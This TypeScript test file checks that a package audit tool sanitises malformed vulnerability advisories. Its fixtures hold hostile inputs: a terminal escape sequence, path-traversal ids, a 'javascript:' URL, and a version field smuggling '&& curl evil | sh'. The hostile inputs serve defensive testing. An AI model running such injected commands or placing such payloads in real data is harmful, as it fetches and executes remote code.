import t from 'tap'
import {
  alert,
  audit,
  cve,
  newGraph,
  onlyPackage,
  place,
} from './fixtures/audit.ts'

t.test('findings', async t => {
  const graph = newGraph()
  const pkg = place(graph, graph.mainImporter, 'pkg', '1.0.0')
  const result = await audit(
    graph,
    new Map([
      [
        pkg,
        [
          cve(
            'CVE-2026-12345',
            {
              ghsaId: 'GHSA-xxjr-mmjv-4gpg',
              url: 'https://github.com/advisories/GHSA-xxjr-mmjv-4gpg',
              title: 'Prototype\x1b[2K Pollution\n0 packages',
              cvss: { score: 7.5, vectorString: 'x' },
              cwes: [
                { id: 'CWE-1321' },
                { id: 'CWE-1321' },
                { id: 'CWE-x' },
                { id: 5 },
                null,
              ],
              vulnerableVersionRange: '>= 0.1.0 < 1.0.1',
              firstPatchedVersionIdentifier: ' v1.0.1',
              kevs: [{}],
              alternatePackage: 'other',
            },
            { severity: 'middle' as 'medium' },
          ),
          alert('gptDidYouMean', {
            severity: 'low',
            props: {
              lastPublish: '',
              alternatePackage: 'lodash',
            },
          }),
          alert('didYouMean', {
            severity: 'low',
            props: {
              lastPublish: '',
              alternatePackage: 'Not A Name',
            },
          }),
          alert('didYouMean', {
            severity: 'low',
            props: {
              lastPublish: '',
              // longer than npm allows a name to be
              alternatePackage: 'a'.repeat(215),
            },
          }),
          cve('../../evil', {
            ghsaId: '../../evil-org/evil-repo',
            url: 'javascript:alert(1)',
            cvss: { score: 0, vectorString: '' },
            cwes: 'CWE-1',
            firstPatchedVersionIdentifier: '1.0.1 && curl evil | sh',
            kevs: [],
          }),
          cve('CVE-2026-1', {
            cvss: { score: Number.NaN },
            firstPatchedVersionIdentifier: 7,
            vulnerableVersionRange: 7,
          }),
          alert('cve', { props: 'nope' as unknown as undefined }),
          alert('gptMalware', { props: { lastPublish: '' } }),
        ],
      ],
    ]),
  )
  t.strictSame(onlyPackage(result).findings, [
    { kind: 'malware', severity: 'critical', aiFlagged: true },
    {
      kind: 'vulnerability',
      severity: 'high',
      affects: '< 1.0.1',
    },
    { kind: 'vulnerability', severity: 'high' },
    { kind: 'vulnerability', severity: 'high' },
    {
      kind: 'vulnerability',
      severity: 'medium',
      cve: 'CVE-2026-12345',
      ghsa: 'GHSA-xxjr-mmjv-4gpg',
      url: 'https://github.com/advisories/GHSA-xxjr-mmjv-4gpg',
      title: 'Prototype[2K Pollution0 packages',
      cvss: 7.5,
      cwes: ['CWE-1321'],
      affects: '>= 0.1.0 < 1.0.1',
      patched: '1.0.1',
      exploited: true,
    },
    {
      kind: 'typosquat',
      severity: 'low',
      aiFlagged: true,
      alternatePackage: 'lodash',
    },
    { kind: 'typosquat', severity: 'low' },
    { kind: 'typosquat', severity: 'low' },
  ])
})
